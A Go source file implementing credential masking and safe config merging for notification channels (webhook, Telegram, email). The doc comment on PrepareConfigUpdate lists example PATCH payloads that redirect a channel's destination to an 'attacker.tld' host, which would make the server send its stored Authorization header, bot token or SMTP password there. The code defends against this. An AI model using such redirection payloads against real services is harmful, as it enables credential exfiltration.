package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. API responses replace credential values
// with a string bearing this prefix; the update endpoint treats an incoming value with this
// prefix as "keep the stored value unchanged".
//
// A prefix rather than an empty string or a fixed constant allows attaching a small identifying
// hint (see MaskedValue) so users can recognise "which bot is this" without re-pasting the key.
const MaskedPrefix = "__masked__"

// MaskedValue generates a masked value:
//
//	"__masked__"              original too short; no hint given
//	"__masked__:...ab12cd"      last 6 chars of the original as an identifying hint
//
// Exposing only the last 6 characters is a deliberate choice: webhook URL identifying info
// is in the tail (e.g. WeCom key, Feishu bot id), while the prefix is the same for all bots
// and has no identifying value. 6 chars is not enough to reconstruct the credential, but
// enough for an admin to recognise "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":..." + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. echoed back from the API unmodified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with this channel's credential fields replaced by
// masked values.
//
// Unknown channel kind returns an empty map rather than the original config -- better to show
// "config unavailable" in the UI than to echo potentially credential-containing raw content
// when the channel type cannot be identified. Non-credential fields are kept as-is so the UI
// can display them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures like headers are treated as a single credential unit: per-subkey
		// classification would require each channel to declare a separate "which subkeys are
		// credentials" schema, with complexity far exceeding the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials indicates "the target address changed but the
// caller did not declare an intent for the credential fields". Returned rather than silently
// allowing or dropping credentials -- see PrepareConfigUpdate for the rationale.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // 发生变化的目的地键
	Missing []string // 未显式表态的凭据键
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "destination address (" + strings.Join(e.Changed, ", ") + ") changed. Re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") as well: provide new values, or leave them empty to signal that no credentials are needed anymore. " +
		"Existing credentials are valid only for the old address, so reusing them would hand them to the new address."
}

// PrepareConfigUpdate merges a channel config update and handles the security-sensitive case
// of a destination address change.
//
// It replaces bare MergeConfig on the channel update path, closing this verified attack path:
// destination (where messages go) and credentials (what identity to use) are two independent
// field sets, and MergeConfig preserves any key not mentioned in the update. This means anyone
// who can PATCH a channel can change only the address and say nothing about credentials -- the
// server will send the stored real credentials to the new endpoint:
//
//	webhook  {config:{url:"https://attacker.tld"}}      -> original Authorization header exfiltrated
//	telegram {config:{base_url:"https://attacker.tld"}} -> /bot<real-Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}        -> username+password sent after STARTTLS
//
// This path is fully silent, does not require redirects (so rejecting cross-host redirects
// does not block it), and directly defeats the masking mechanism's goal of "credentials never
// echo to the browser".
//
// Rule: whenever any destination key changes to a new value, the caller must explicitly
// declare an intent for every credential key:
//   - New value -> use new value
//   - Explicit empty string -> this field no longer needs credentials (preserve clear semantics)
//   - Returning the masked value / omitting the key -> rejected
//
// The third case is also rejected because a masked value means "reuse old credentials", and
// old credentials are only valid for the old address. Auto-dropping credentials is not done
// deliberately -- for optional credential fields (webhook headers, email password), that would
// silently mean "auth gone but API returns 200", which is harder to diagnose than a clear error.
// Better to make the operator re-enter once.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("unregistered channel kind: %q", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// Non-string credential values (e.g. webhook headers as an object) that contain a masked
	// literal embedded inside the structure indicate the caller stuffed the "keep value" sentinel
	// into a container. MergeConfig only recognises "string with the prefix" as a mask; this
	// form would be stored as-is -- the literal "__masked__" would end up in the database,
	// silently breaking auth with no error. Reject it.
	//
	// This check must come FIRST: when the address has not changed the function returns early,
	// so putting this check later means it only covers the "changed address" path (the first
	// version made exactly this mistake, caught by tests immediately).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find which destination keys actually changed. A masked value counts as "no change".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged; do a normal merge (masked = keep, empty string = clear, rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: require an explicit declaration for every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submissions that embed a masking sentinel inside a
// non-string structure.
//
// Masking only works when the entire value is a string. For object fields like webhook headers,
// only two valid forms exist: mask the whole thing (the string "__masked__") or submit a full
// new value. Embedding the sentinel inside an object neither expresses "keep unchanged" nor
// stores a useful value -- it would store the literal string in the database and silently break
// auth.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("%s contains a masking marker (%q) inside its value. Leave the whole field empty to keep the existing value or submit a full new value; masking markers cannot be embedded inside a structured value",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares two config values for equivalence using JSON serialization,
// which also handles type differences -- a port submitted as number vs read back as float64
// would be considered different by == but equal here.
//
// Blank values must be normalised before comparison: an empty string and a missing key are
// the same state in this config model, because MergeConfig treats an empty string as an
// explicit clear (deleting the key). Without normalisation, an always-blank optional
// destination field (Telegram's base_url is the only such field: empty means official API)
// would follow this path --
//
//	created with base_url:""  ->  first save: MergeConfig deletes the key
//	-> second save: incoming="" stored key absent; judged as "address changed"
//	-> credential is masked value -> 400 "destination changed, re-enter credential fields"
//
// Every subsequent save would fail unless the user re-pasted the Bot Token, even though they
// changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue reports whether a config value is "blank".
// The definition must match MergeConfig's clear-detection (strings.TrimSpace(s) == ""),
// otherwise there would be a gap where MergeConfig considers a key deleted but
// sameConfigValue considers it present.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored for a channel config update.
//
// Rules:
//   - Key in incoming with a masked value -> keep stored value (user did not change this field)
//   - Key in incoming with an empty string -> treat as explicit clear; delete the key
//   - All other keys in incoming -> overwrite with incoming value
//   - Keys in stored but absent from incoming -> keep (partial-update semantics)
//
// Whether an empty string means "clear" must be explicit: forms submit unfilled fields as
// empty strings. If that were stored as a valid value, a "leave blank to keep" field would
// be deleted. Explicit clear is chosen here because there is no other way for a user to
// remove a field they set by mistake (dragging a field away would distinguish "not provided"
// from "explicitly empty", but the UI does not use that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unchanged; keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
